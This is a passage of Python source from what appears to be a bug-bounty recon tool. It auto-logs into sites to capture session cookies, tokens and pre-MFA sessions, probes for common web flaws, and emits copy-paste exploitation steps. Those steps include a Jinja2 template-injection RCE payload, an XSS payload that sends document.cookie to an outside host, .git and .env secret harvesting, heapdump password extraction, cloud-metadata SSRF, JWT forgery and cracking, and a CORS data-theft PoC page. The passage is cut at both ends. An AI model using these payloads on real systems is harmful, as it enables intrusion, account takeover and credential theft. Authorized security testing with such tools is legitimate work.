        return ("", "")
    cred_str, pre_mfa = "", ""
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            ctx = browser.new_context(ignore_https_errors=True)
            page = ctx.new_page()
            page.goto(login_url, wait_until="domcontentloaded", timeout=25000)

            def _fill_user():
                for sel in ('input[type=email]', 'input[name*=email i]', 'input[name*=user i]',
                            'input[id*=email i]', 'input[id*=user i]', 'input[autocomplete=username]'):
                    el = page.query_selector(sel)
                    if el:
                        el.fill(user); return True
                return False

            def _fill_pass():
                el = page.query_selector('input[type=password]')
                if el:
                    el.fill(pw); return True
                return False

            def _submit():
                for sel in ('button[type=submit]', 'input[type=submit]',
                            'button:has-text("Sign in")', 'button:has-text("Log in")',
                            'button:has-text("Continue")', 'button:has-text("Next")'):
                    el = page.query_selector(sel)
                    if el:
                        el.click(); return True
                page.keyboard.press("Enter"); return True

            _fill_user()
            if not _fill_pass():            # two-step flow: submit email, then password
                _submit(); page.wait_for_timeout(1500); _fill_pass()
            _submit()
            page.wait_for_timeout(2500)

            def _cookie_str():
                pairs = {c["name"]: c["value"] for c in ctx.cookies()}
                return _cookie_header_from_pairs(pairs)

            # pre-MFA: an OTP/2FA field present now = session captured BEFORE 2nd factor
            mfa_present = any(page.query_selector(s) for s in
                              ('input[name*=otp i]', 'input[name*=code i]', 'input[name*=mfa i]',
                               'input[autocomplete=one-time-code]'))
            if mfa_present:
                cs = _cookie_str()
                if cs:
                    pre_mfa = f"Cookie: {cs}"
                page.wait_for_timeout(500)

            # token in storage?
            tok = ""
            try:
                tok = page.evaluate(
                    "() => { const ks=['access_token','accessToken','token','jwt','id_token','authToken'];"
                    "for (const s of [localStorage,sessionStorage]) for (const k of ks){const v=s.getItem(k); if(v&&v.length>=10) return v;} return ''; }")
            except Exception:
                pass
            cs = _cookie_str()
            if tok:
                cred_str = f"Bearer {tok}"
            elif cs:
                cred_str = f"Cookie: {cs}"
            ctx.close(); browser.close()
    except Exception as e:
        if HTTP_CFG.get("verbose"):
            console.print(f"  browser login error: {e}" if HAS_RICH else f"  browser login error: {e}")
    return (cred_str, pre_mfa)


def resolve_auto_auth(args, base_url: str) -> None:
    """Turn --creds-a/--creds-b (+ --login-url) into usable --auth-* header strings
    by actually logging in, verifying the session, and only then populating args.
    Raw --auth-a/-b that the user passed always win and are left untouched."""
    from urllib.parse import urljoin
    login_url = getattr(args, "login_url", "") or base_url
    check_urls = [getattr(args, "auth_check_url", "")] + \
                 [urljoin(base_url.rstrip("/") + "/", p) for p in
                  ("/api/me", "/api/account", "/api/auth/signed-in", "/api/preferences")]
    use_browser = bool(getattr(args, "login_browser", False))

    def _login(creds):
        u, pw = _split_creds(creds)
        if not (u and pw):
            return ("", "")
        if use_browser:
            cs, pm = auto_login_browser(login_url, u, pw)
            if cs:
                return (cs, pm)
            return auto_login_http(login_url, u, pw, getattr(args, "login_api", ""))  # fallback
        cs, pm = auto_login_http(login_url, u, pw, getattr(args, "login_api", ""))
        if not cs and HAS_PLAYWRIGHT:          # HTTP failed → try the browser
            cs, pm = auto_login_browser(login_url, u, pw)
        return (cs, pm)

    # Account A
    if not getattr(args, "auth_a", "") and getattr(args, "creds_a", ""):
        cs, pm = _login(args.creds_a)
        if cs and verify_session(cs, check_urls):
            args.auth_a = cs
            console.print("  ✓ auto-login A: session captured & verified"
                          if HAS_RICH else "  auto-login A OK")
            if pm and not getattr(args, "auth_a_pre_mfa", ""):
                args.auth_a_pre_mfa = pm
        else:
            console.print("  [yellow]✗ auto-login A failed (no verified session — check --login-url/--creds-a or try --login-browser)[/yellow]"
                          if HAS_RICH else "  auto-login A FAILED")
    # Account B
    if not getattr(args, "auth_b", "") and getattr(args, "creds_b", ""):
        cs, _ = _login(args.creds_b)
        if cs and verify_session(cs, check_urls):
            args.auth_b = cs
            console.print("  ✓ auto-login B: session captured & verified"
                          if HAS_RICH else "  auto-login B OK")
        else:
            console.print("  [yellow]✗ auto-login B failed[/yellow]"
                          if HAS_RICH else "  auto-login B FAILED")
    # default the reset-email to A's username when it's an address
    if not getattr(args, "reset_email", "") and getattr(args, "creds_a", ""):
        u, _ = _split_creds(args.creds_a)
        if u and "@" in u:
            args.reset_email = u


def run_auto_manual(result: "ScanResult", scan_urls: list, base_url: str, domain: str,
                    args) -> list:
    """Execute the manual playbook across the full discovered surface and return
    findings. Unauthenticated probes always run (they self-confirm); blind active
    probes need --active + OOB; auth-bound probes need your test-account creds."""
    out = []
    active = bool(getattr(args, "active", False))
    oob    = getattr(args, "oob", "") or ""

    # Full target surface — every parameterised URL we found, not scan_urls[:3].
    targets = active_param_targets(result, scan_urls, base_url)
    ep_urls = list(dict.fromkeys(
        [_am_resolve(u, base_url) for u in (result.endpoints or [])] + scan_urls))[:40]

    console.print(f"  surface: {len(targets)} parameterised URL(s), {len(ep_urls)} endpoint(s)"
                  if HAS_RICH else
                  f"  auto-manual surface: {len(targets)} param URLs, {len(ep_urls)} endpoints")

    # 1) 401/403 → access-control bypass walk, over EVERY discovered endpoint.
    denied = []
    for u in ep_urls:
        try:
            st, _, _ = http_get(u, follow=False, timeout=8)
            if st in (401, 403):
                denied.append(u)
        except Exception:
            pass
    for u in denied[:20]:
        try:
            out.extend(detect_access_control_bypass(u))
        except Exception:
            pass

    # 2) Self-confirming unauth probes across the param surface (reflection-based).
    for u in targets:
        for fn in (detect_open_redirects, detect_reflected_xss, detect_ssti,
                   detect_cache_poisoning):
            try:
                out.extend(fn(u))
            except Exception:
                pass

    # 3) CORS reflection on each endpoint (evil + null + subdomain origins).
    cors_origins = [f"https://evil-{domain}", "https://evil.com", "null",
                    f"https://{domain}.evil.com"]
    for u in ep_urls[:12]:
        try:
            out.extend(check_cors(u, cors_origins))
        except Exception:
            pass

    # 4) Blind injection across the whole param surface → OOB confirm/drop.
    #    Skip if --deep already covered it this run (dedup would merge, but save work).
    if active and not getattr(args, "deep", False):
        for df in run_deep_injection(targets, oob=oob, active=active):
            out.append(df)

    # 5) Auth-bound recipes (your own accounts only).
    hdr_a = auth_headers(getattr(args, "auth_a", "") or "")
    hdr_b = auth_headers(getattr(args, "auth_b", "") or "")
    if hdr_a or hdr_b:
        console.print("  auth probes: cross-account IDOR + MFA/step-up"
                      if HAS_RICH else "  auth-bound probes enabled")
        try:
            out.extend(idor_cross_account(result, base_url, hdr_a, hdr_b))
        except Exception:
            pass
    hdr_premfa = auth_headers(getattr(args, "auth_a_pre_mfa", "") or "")
    if hdr_premfa:
        try:
            out.extend(auth_workflow_probe(result, base_url, hdr_premfa))
        except Exception:
            pass
    reset_email = getattr(args, "reset_email", "") or ""
    if reset_email:
        try:
            out.extend(reset_host_injection(base_url, reset_email))
        except Exception:
            pass
    return out


# ── NEW: ASCII severity bar chart ─────────────────────────────────────────────
def print_ascii_chart(findings: list):
    counts = {}
    for f in findings:
        s = f.get("severity","Info")
        counts[s] = counts.get(s,0) + 1
    total = max(len(findings), 1)
    bar_max = 30
    print("\n📊 Severity Distribution")
    print("─" * 50)
    for sev in ["Critical","High","Medium","Low","Info"]:
        c = counts.get(sev, 0)
        bar_len = int((c / total) * bar_max)
        bar = "█" * bar_len
        em = SEV_EMOJI.get(sev,"⚪")
        print(f"  {em} {sev:<10} {bar:<30} {c}")
    print("─" * 50)

# ── Report generation ─────────────────────────────────────────────────────────
# ══════════════════════════════════════════════════════════════════════════════
#  EXPLOITATION LAYER — turn a raw finding into something reportable
#  For each finding: a report VERDICT + concrete exploitation/PoC steps + impact.
#  Verdicts:  yes    = exploitable, demonstrable impact (worth a report)
#             manual = real only if you prove concrete impact by hand first
#             no     = hardening/informational, NOT a standalone bounty report
# ══════════════════════════════════════════════════════════════════════════════
VERDICT_LABEL = {"yes":"✅ EXPLOITABLE", "manual":"🔶 NEEDS MANUAL PROOF",
                 "no":"⛔ NOT REPORTABLE ALONE"}

# ── Framework mapping (inspired by BitterSecurity/Decepticon's recon-methodology,
#    Apache-2.0; the referenced frameworks — MITRE ATT&CK, OWASP Top 10 / WSTG —
#    are public standards). Tagging findings to recognised frameworks is what makes
#    a report read as professional to a triager. ────────────────────────────────
FRAMEWORK_MAP = {
    "ssrf":                ("T1190 Exploit Public-Facing App", "A10:2021 SSRF",                    "WSTG-INPV-19"),
    "idor":                ("T1190 Exploit Public-Facing App", "A01:2021 Broken Access Control",   "WSTG-ATHZ-04"),
    "xss":                 ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-CLNT-01"),
    "xss-dalfox":          ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-CLNT-01"),
    "ssti":                ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-18"),
    "sqli":                ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-05"),
    "lfi":                 ("T1083 File & Directory Discovery", "A01:2021 Broken Access Control",   "WSTG-ATHZ-01"),
    "xxe":                 ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-INPV-07"),
    "open-redirect":       ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-CLNT-04"),
    "cors":                ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-CLNT-07"),
    "headers":             ("—",                                "A05:2021 Security Misconfig",      "WSTG-CONF-01"),
    "cve-fingerprint":     ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
    "outdated-lib":        ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
    "cache-poison":        ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-INPV-19"),
    "graphql":             ("T1190 Exploit Public-Facing App",  "API8:2023 Security Misconfig",     "WSTG-APIT-01"),
    "jwt":                 ("T1550 Use Alternate Auth Material","A07:2021 Auth Failures",           "WSTG-SESS-01"),
    "dns-takeover":        ("T1584.001 Compromise Domains",     "A05:2021 Security Misconfig",      "WSTG-CONF-10"),
    "s3":                  ("T1530 Data from Cloud Storage",    "A05:2021 Security Misconfig",      "WSTG-CONF-11"),
    "exposure":            ("T1592 Gather Victim Host Info",    "A05:2021 Security Misconfig",      "WSTG-CONF-04"),
    "tls":                 ("—",                                "A02:2021 Cryptographic Failures",  "WSTG-CRYP-01"),
    "dns-sec":             ("T1590 Gather Victim Network Info", "A05:2021 Security Misconfig",      "WSTG-INFO-02"),
    "cookies":             ("T1539 Steal Web Session Cookie",   "A07:2021 Auth Failures",           "WSTG-SESS-02"),
    "waf":                 ("T1590 Gather Victim Network Info", "—",                                "WSTG-INFO-10"),
    "idn-homoglyph":       ("T1583.001 Acquire Domains",        "—",                                "WSTG-CLNT-04"),
    "prototype-pollution": ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-11"),
    "race-condition":      ("T1190 Exploit Public-Facing App",  "A04:2021 Insecure Design",         "WSTG-BUSL-13"),
    "js-secrets":          ("T1552 Unsecured Credentials",      "A05:2021 Security Misconfig",      "WSTG-CONF-04"),
    "github":              ("T1593.003 Search Open Websites",   "A05:2021 Security Misconfig",      "WSTG-INFO-05"),
    "actuator":            ("T1552 Unsecured Credentials",      "A05:2021 Security Misconfig",      "WSTG-CONF-05"),
    "crlf":                ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-16"),
    "rce":                 ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-12"),
    "nosqli":              ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-05"),
    "access-bypass":       ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-ATHZ-02"),
    "cve-feed":            ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
}

def framework_for(category: str) -> dict:
    """Map a finding category to MITRE ATT&CK / OWASP Top-10 / OWASP WSTG tags."""
    mitre, owasp, wstg = FRAMEWORK_MAP.get((category or "").lower(),
        ("T1595 Active Scanning", "—", "WSTG-INFO-01"))
    return {"mitre": mitre, "owasp": owasp, "wstg": wstg}

def _exp(verdict, impact, steps, poc=None):
    return {"verdict": verdict, "impact": impact, "steps": steps, "poc": poc}

def exploitation_for(f: dict, domain: str) -> dict:
    """Return an exploitation plan for a finding. Steps are copy-paste ready and
    scoped to the finding's own URL — this is what you actually put in a report."""
    cat  = (f.get("category") or "").lower()
    url  = f.get("url") or f.get("host") or f"https://{domain}"
    ev   = (f.get("evidence") or f.get("snippet") or "").lower()
    path = urlparse(url).path.lower() if "://" in url else ""
    host = urlparse(url).netloc or domain

    # ── Exposures: branch on exactly what is exposed ──────────────────────────
    if cat == "exposure":
        if f.get("severity") == "Info" or path in BENIGN_PATHS:
            return _exp("no", "Public/benign file — informational only, not a standalone bounty.",
                ["Do not submit. Note it only as context (e.g. a path in robots.txt that reveals a hidden endpoint worth testing)."])
        if ".git" in path:
            return _exp("yes", "Full source-code & secret disclosure (often creds/keys in history).",
                [f'git-dumper {url.rsplit("/.git",1)[0]}/.git/ loot/   # or: wget -r {url}',
                 "cd loot && git log -p | grep -iE \"password|secret|api[_-]?key|token\"",
                 "Recover removed files: git checkout -- . ; review config/.env in history"])
        if ".env" in path:
            return _exp("yes", "Credential/API-key disclosure → pivot to the services those creds unlock.",
                [f'curl -s "{url}"',
                 "Extract KEY=VALUE pairs; validate each live key (AWS: aws sts get-caller-identity, etc.)",
                 "Report the leak AND any access the keys granted (that is the real impact)."])
        if "/metrics" in path:
            return _exp("manual", "Internal telemetry disclosure. Only report if it leaks internal "
                                  "hostnames, routes, tenant/user counts, or versions — raw counters alone are weak.",
                [f'curl -s "{url}" | grep -iE "host|url|route|path|target|addr|version|email" | sort -u',
                 "Screenshot any internal hostname / private IP / route it reveals.",
                 "Chain: if a Prometheus pushgateway, test unauth metric injection."])
        if "actuator" in path:
            return _exp("yes", "Spring Actuator: env secrets, heap dump with credentials, sometimes RCE via jolokia.",
                [f'curl -s "{url.rsplit("/actuator",1)[0]}/actuator/env" | jq . | grep -i "pass\\|secret\\|key"',
                 f'curl -s "{url.rsplit("/actuator",1)[0]}/actuator/heapdump" -o heap.bin && strings heap.bin | grep -i password',
                 "If /actuator/jolokia present: attempt MBean RCE (well-documented chain)."])
        if "swagger" in path or "openapi" in path or "/graphql" in path:
            return _exp("manual", "API surface disclosure → hunt broken-auth/IDOR on the documented routes.",
                [f'Open {url} and import the spec into Postman/Burp.',
                 "Call each endpoint unauthenticated and as a low-priv user; look for data you shouldn't see.",
                 "The reportable bug is the broken endpoint you find, not the spec itself."])
        if path.endswith(".map"):
            return _exp("manual", "Source map → recovers original client source (may reveal endpoints/keys/logic).",
                [f'curl -s "{url}" -o app.js.map && npx shuji app.js.map -o src/   # or source-map-explorer',
                 "Grep recovered source for api keys, internal endpoints, auth logic to attack."])
        return _exp("manual", "Reachable non-public resource — confirm it exposes data/function you shouldn't reach.",
            [f'curl -si "{url}"', "Demonstrate concrete sensitive content before reporting."])

    if cat == "cors":
        # Never auto-claim EXPLOITABLE: a reflected origin is only a real bug when
        # the endpoint returns per-user/credentialed data. That needs a logged-in
        # confirmation the scanner cannot do unauthenticated.
        return _exp("manual",
            "Cross-origin theft of authenticated data — ONLY if this endpoint returns "
            "credentialed/sensitive content. Same-origin reflection and public/health "
            "endpoints are NOT bugs; confirm with a logged-in session before reporting.",
            [f'Confirm reflection: curl -si -H "Origin: https://evil.example.com" "{url}" | grep -i access-control',
             "Log in, then open the generated CORS PoC HTML from another origin — does it read YOUR private data?",
             "Impact proof = screenshot of real victim/account data exfiltrated cross-origin. No private data = not reportable."], poc="cors")

    if cat == "open-redirect":
        return _exp("manual", "Phishing, and OAuth/SSO token theft when the param is an OAuth redirect_uri.",
            [f'Confirm 3xx to attacker host: curl -si "{url}"',
             "If it is an OAuth redirect_uri: chain to steal the auth code/token (that is the High-impact report).",
             "Otherwise frame it as credential-phishing; standalone open-redirect is often Low."])

    if cat == "ssrf":
        return _exp("manual", "Internal network / cloud-metadata access → credential theft → sometimes RCE.",
            [f'Inject your OOB listener: {url}  (watch interactsh/Collaborator for a hit)',
             "On a hit, target cloud metadata: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
             "Escalate with gopher:// to hit internal services; report the internal resource you actually reached."])

    if cat == "idor":
        return _exp("manual", "Cross-account data access/modification (OWASP API1) — classic High/Critical.",
            [f'As user A, note the object id at {url}.',
             'As user B (different token), request A\'s id: curl -si -H "Authorization: Bearer <TOKEN_B>" "<url>/<A_id>"',
             "Impact proof = user B successfully reads/edits user A's data. Two accounts required."])

    if cat == "ssti":
        return _exp("yes", "Server-side template injection → RCE on most engines.",
            [f'Re-confirm the computed product is reflected (not the literal payload): curl -s "{url}"',
             "Identify the engine: {{7*7}}=49 Jinja2/Twig · ${7*7}=49 Freemarker/Spring · <%= 7*7 %>=49 ERB",
             "Jinja2 RCE: {{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
             "Automate with tplmap / SSTImap; put the `id` command output in the report as proof."])

    if cat == "xss":
        stored = "stored" in (f.get("title", "") + ev).lower()
        return _exp("manual",
            "Session/credential theft, actions-as-victim, or ATO when it fires in an authed/admin view.",
            [f'Reflect a unique marker first (no alert): curl -s "{url}" | grep -o "zzmarkerzz"  # prove the sink',
             "Confirm execution in a real browser; context decides the payload "
             "(HTML: <svg onload=...> · attribute: \"><svg/onload=...> · JS string: ';alert(1)//).",
             "Impact PoC (not alert(1)): <img src=x onerror=\"fetch('https://OOB?c='+btoa(document.cookie))\">",
             ("Stored: show it executes for a DIFFERENT user/session than the one who injected it."
              if stored else "If reflected, check it is not Self-XSS — it must fire without the victim pasting anything.")])

    if cat == "graphql":
        return _exp("manual", "Schema disclosure → find unauth mutations / IDOR; batching → brute/rate-limit bypass.",
            ['Dump schema, then enumerate mutations and sensitive queries.',
             "Call them unauthenticated / as low-priv; the reportable bug is the exposed operation, not introspection itself."])

    if cat == "jwt":
        if "none" in ev or "alg:none" in (f.get("title","").lower()):
            return _exp("yes", "Auth bypass / full account takeover via unsigned token.",
                ['Decode the JWT, set header alg to "none", strip the signature, set sub/role to a victim/admin.',
                 "Replay it; if accepted you have ATO. That acceptance is the proof."])
        return _exp("manual", "Potential key confusion / weak-secret signing.",
            ["If HS256: hashcat -m 16500 <jwt> rockyou.txt to crack the secret, then forge.",
             "If RS256: test HS256 key-confusion with the public key as HMAC secret."])

    if cat == "dns-takeover":
        return _exp("yes", "Subdomain takeover → serve attacker content on a trusted subdomain (cookie theft, phishing, OAuth).",
            [f'Claim the dangling service named in the CNAME for {host}.',
             "Host a proof page; screenshot your content served on the victim subdomain."])

    if cat == "s3":
        det = (f.get("detail") or "").lower()
        # A private (403) bucket is NOT exploitable — only flag public reads.
        if "publicly readable" in det or f.get("severity") == "Critical":
            return _exp("yes", "Public cloud bucket read (and sometimes write) — data disclosure / content injection.",
                [f'aws s3 ls s3://<bucket> --no-sign-request',
                 "aws s3 cp s3://<bucket>/<object> . --no-sign-request   # prove read",
                 "Test write: aws s3 cp evil.txt s3://<bucket>/ --no-sign-request (only if write is in scope)."])
        return _exp("no", "Bucket name resolves but access is denied (403) — the bucket is private. "
                          "Informational: confirms naming, not a standalone bug.",
            ["Re-test periodically / with other regions; only reportable if it becomes readable or writable."])

    if cat == "cache-poison":
        return _exp("manual", "Persistent XSS/redirect served to other users via the shared cache.",
            [f'Confirm your injected Host reflects AND the response is cached (X-Cache/Age).',
             "Prove it poisons a victim: request without your header shows your payload (use a safe marker, not real XSS)."])

    if cat in ("outdated-lib","cve-fingerprint"):
        return _exp("manual", "Known-CVE exposure — impact depends on reachable sink.",
            [f'Confirm the exact version at {url}.',
             "Find the matching public PoC for that CVE and demonstrate it against a reachable path.",
             "Report only with a working PoC — a version banner alone is usually informational."])

    if cat == "headers":
        # Missing headers are NOT a standalone bounty (triagers reject them).
        # Verdict stays "no" so they don't pollute the chase-list — but if frame
        # protection is absent we still hand over a clickjacking PoC + how to check,
        # since that's the one path that could become real with a framable action.
        clickjack = ("x-frame-options" in ev) and ("content-security-policy" in ev)
        if clickjack:
            return _exp("no", "Hardening gap. Clickjacking is only reportable if a SENSITIVE state-changing "
                              "action can be framed — otherwise triagers reject it.",
                ["Open the generated clickjacking PoC HTML; does the page frame?",
                 "Find a sensitive one-click action (delete, transfer, change email) that works framed.",
                 "Only THEN is it reportable — bare 'missing X-Frame-Options' is not."], poc="clickjack")
        csp_absent = "content-security-policy" in ev
        steps = [f'Confirm which headers are absent: curl -sI "{url}"']
        if csp_absent:
            steps.append("No CSP means an injection here isn't mitigated — go HUNT a reflected/stored "
                         "XSS on this host; the XSS is the bug, missing-CSP is just why it works.")
        steps.append("Do not submit the missing header alone — it's rejected as a hardening gap.")
        return _exp("no", "Missing security headers are hardening gaps; not an independently rewardable bug.",
            steps)

    if cat in ("tls","dns-sec","cookies","waf","idn-homoglyph"):
        return _exp("no", "Best-practice / hardening finding — generally out of scope or non-paying on its own.",
            ["Do not submit standalone; mention only as context inside a real vulnerability report."])

    return _exp("manual", "Validate and demonstrate concrete impact before reporting.",
        [f'Reproduce: {f.get("command") or url}'])

def generate_poc_files(findings: list, domain: str, out_dir: Path):
    """Write real PoC artifacts (clickjacking / CORS) the user can open in a browser."""
    poc_dir = out_dir / "poc"
    made = False
    for f in findings:
        exp = f.get("exploit") or {}
        kind = exp.get("poc")
        url = f.get("url") or f"https://{domain}"
        if kind == "clickjack":
            poc_dir.mkdir(parents=True, exist_ok=True); made = True
            p = poc_dir / f"clickjacking_{urlparse(url).netloc or domain}.html"
            p.write_text(f"""<!doctype html><html><head><meta charset="utf-8">
<title>Clickjacking PoC — {url}</title></head><body>
<h3>Clickjacking PoC for {url}</h3>
<p>If the target renders below, it lacks frame protection. Overlay a lure over a
sensitive button to prove UI-redress. Only a report if a sensitive action is framable.</p>
<iframe src="{url}" width="1000" height="700" style="opacity:0.5;border:2px solid red"></iframe>
</body></html>""", encoding="utf-8")
            f["poc_file"] = str(p)
        elif kind == "cors":
            poc_dir.mkdir(parents=True, exist_ok=True); made = True
            p = poc_dir / f"cors_{urlparse(url).netloc or domain}.html"
            p.write_text(f"""<!doctype html><html><head><meta charset="utf-8">
<title>CORS exfil PoC — {url}</title></head><body>
<h3>CORS credentialed-read PoC for {url}</h3>
<pre id="out">running…</pre>
<script>
// Host this on an attacker origin, open it while logged into the target.
fetch("{url}", {{credentials:"include"}})
  .then(r => r.text())
  .then(d => {{ document.getElementById('out').textContent = d.slice(0,2000);
               /* real attacker would POST d to their server */ }})
  .catch(e => document.getElementById('out').textContent = "blocked: " + e);
</script></body></html>""", encoding="utf-8")
            f["poc_file"] = str(p)
    return poc_dir if made else None

def attach_exploitation(result: ScanResult, domain: str, out_dir: Path):
    for f in result.findings:
        f["exploit"] = exploitation_for(f, domain)
        f["framework"] = framework_for(f.get("category") or f.get("type") or "")
    result.attack_chains = build_attack_chains(result.findings)
    generate_poc_files(result.findings, domain, out_dir)

def generate_markdown(result: ScanResult, out_path: Path):
    sev_counts = {}
    for f in result.findings:
        s = f.get("severity","Info")
        sev_counts[s] = sev_counts.get(s,0) + 1

    lines = [
        f"# Bounty Recon Report — {result.target}",
        f"",
        f"| | |",f"|---|---|",
        f"| **Generated** | {result.timestamp} |",
        f"| **Tool** | bounty_recon.py v{VERSION} |",
        f"| **Vantage** | Open internet, no proxy, read-only |",
        f"","---","",
        "## Executive Summary","",
        "| Severity | Count |","|----------|-------|",
    ]
    for sev in ["Critical","High","Medium","Low","Info"]:
        c = sev_counts.get(sev,0)
        lines.append(f"| {SEV_EMOJI.get(sev,'')} **{sev}** | {c} |")
    lines += [f"| ✅ Passed | {len(result.passed)} |",""]

    # ── Attack Chains (auto-assembled from the findings present) ──────────────
    chains = getattr(result, "attack_chains", None)
    if chains is None:
        chains = build_attack_chains(result.findings)
    if chains:
        lines += ["## 🔗 Attack Chains (auto-assembled)","",
                  "> Chains whose prerequisites are present in this scan. Each is a hypothesis to "
                  "prove end-to-end, not a confirmed exploit — validate every step before reporting.",""]
        for ch in chains:
            lines.append(f"### {SEV_EMOJI.get(ch.get('severity','Info'),'')} {ch['name']} "
                         f"({ch.get('severity','Info')})")
            lines.append(f"*Triggered by:* {', '.join('`'+m+'`' for m in ch.get('matched_on',[]))}  ")
            if ch.get("impact"):
                lines.append(f"**Impact:** {ch['impact']}")
            lines.append("")
            for i, step in enumerate(ch.get("steps", []), 1):
                lines.append(f"{i}. {step}")
            lines.append("")
        lines += ["---",""]

    if result.waf_detected:
        lines += ["## WAF Detection",""]
        for host, waf in result.waf_detected.items():
            if waf.get("vendor"):
                lines.append(f"- `{host}`: **{waf['vendor']}** (confidence: {waf['confidence']})")
                for tip in waf.get("bypass_tips",[])[:3]:
                    lines.append(f"  - Bypass tip: {tip}")
        lines += [""]

    if result.subdomains:
        lines += ["## Discovered Subdomains",""]
        for s in result.subdomains[:50]: lines.append(f"- `{s}`")
        if len(result.subdomains) > 50: lines.append(f"- *... and {len(result.subdomains)-50} more*")
        lines += [""]

    if result.live_hosts:
        lines += ["## Live Hosts","","| URL | Status | Server |","|-----|--------|--------|"]
        for h in result.live_hosts:
            lines.append(f"| `{h['url']}` | {h['status']} | `{h.get('server','?')}` |")
        lines += [""]

    if result.technologies:
        lines += ["## Technologies Detected",""]
        for host, techs in result.technologies.items():
            lines.append(f"- `{host}`: {', '.join(techs)}")
        lines += [""]

    if result.parameters:
        lines += ["## Mined Parameter Names (from live + Wayback)","",
                  "> Use as custom wordlist for ffuf / param-miner",""]
        lines.append("```")
        lines.extend(result.parameters[:100])
        lines.append("```")
        lines += [""]

    if result.routes:
        lines += ["## Discovered Application Routes",""]
        for r in result.routes[:40]: lines.append(f"- `{r}`")
        lines += [""]

    if result.endpoints:
        lines += ["## Extracted API Endpoints",""]
        for ep in result.endpoints[:50]: lines.append(f"- `{ep}`")
        lines += [""]

    if result.oauth_params:
        lines += ["## OAuth Callbacks & Redirect Targets",""]
        for oa in result.oauth_params[:40]: lines.append(f"- `{oa}`")
        lines += [""]

    if result.ai_triage:
        confirmed = [t for t in result.ai_triage if t.get("decision") == "CONFIRMED"]
        lines += ["## 🤖 AI Triage — Confirmed (submit these)", ""]
        if not confirmed:
            lines += ["_No findings survived AI triage as confirmed._", ""]
        for i, t in enumerate(sorted(confirmed, key=lambda x: -x.get("cvss",0)), 1):
            badge = (f" ✅ cross-model verified (`{t.get('verify_model','')}`)"
                     if t.get("verify_verdict") == "UPHELD" else "")
            lines += [
                f"### {i}. {t.get('report_title') or t.get('title','?')}{badge}",
                "",
                f"**Final severity:** {t.get('final_severity','?')} | **CVSS:** {t.get('cvss',0):.1f} "
                f"`{t.get('cvss_vector','')}` | **Bounty est:** {t.get('bounty_estimate','?')}  ",
                f"**Target:** `{t.get('url','')}`  ",
                "", t.get("summary",""), "",
                f"**Business impact:** {t.get('business_impact','')}", "",
            ]
            if t.get("repro_steps"):
                lines += ["**Reproduction:**", "```"] + [str(s) for s in t["repro_steps"]] + ["```", ""]
            if t.get("commands"):
                lines += ["**Commands:**", "```bash"] + [str(c) for c in t["commands"][:5]] + ["```", ""]
            if t.get("remediation"):
                lines += [f"**Remediation:** {t['remediation']}", ""]
            lines += ["---", ""]

        disputed = [t for t in result.ai_triage if t.get("decision") == "DISPUTED"]
        if disputed:
            lines += ["## ⚖️ AI Triage — Disputed (two models disagree — verify by hand before submitting)", ""]
            for t in disputed:
                lines += [
                    f"- **{t.get('report_title') or t.get('title','?')}** "
                    f"(`{t.get('url','')}`) — first model CONFIRMED, "
                    f"`{t.get('verify_model','')}` called it a false positive.  ",
                    f"  _Verifier:_ {t.get('verify_reasoning','')}  ",
                    f"  _Settle it by:_ {t.get('verify_next_step','')}",
                ]
            lines += [""]

    if result.ai_plan:
        lines += ["## 🤖 AI Attack Plan", "", result.ai_plan, ""]

    if result.ai_analysis:
        lines += ["## 🧠 AI Deep Analysis — gaps & final review", "",
                  "_The AI reviewed the whole scan for what the deterministic modules "
                  "may have missed. Leads are unproven — verify before reporting._", "",
                  result.ai_analysis, ""]

    # Report-worthiness triage: what actually has an exploit path vs. pure noise
    if any(f.get("exploit") for f in result.findings):
        worthy = [f for f in result.findings if (f.get("exploit") or {}).get("verdict") in ("yes","manual")]
        noise  = [f for f in result.findings if (f.get("exploit") or {}).get("verdict") == "no"]
        lines += ["## 🎯 Report Triage — chase these (the rest are hardening noise)", "",
                  f"- ✅/🔶 **{len(worthy)}** findings have an exploitation path worth pursuing",
                  f"- ⛔ **{len(noise)}** are hardening/informational — do **not** submit standalone", ""]
        for f in sorted(worthy, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4)):
            exp = f["exploit"]
            lines.append(f"- {VERDICT_LABEL.get(exp['verdict'],'')} · **[{f.get('severity','')}]** "
                         f"{f.get('title') or f.get('detail','')} — `{f.get('url') or f.get('host','')}`")
        lines += [""]

    lines += ["## Findings",""]
    sorted_f = sorted(result.findings, key=lambda f: SEV_ORDER.get(f.get("severity","Info"),4))
    for i, f in enumerate(sorted_f, 1):
        sev = f.get("severity","Info")
        title = f.get("title") or f.get("detail") or f.get("header","") or "Finding"
        url   = f.get("url") or f.get("host","")
        lines += [f"### {i}. {SEV_EMOJI.get(sev,'')} [{sev}] {title}","",f"**Severity:** {sev}  "]
        if url: lines.append(f"**Target:** `{url}`  ")
        cat = f.get("category","")
        if cat: lines.append(f"**Category:** `{cat}`  ")
        lines.append("**Tool:** `bounty_recon`  ")
        ev = f.get("evidence") or f.get("snippet") or f.get("detail","")
        if ev: lines += ["**Evidence:**","```",ev[:300],"```"]
        if f.get("command"): lines += ["**Reproduce:**","```bash",f["command"],"```"]
        exp = f.get("exploit")
        if exp:
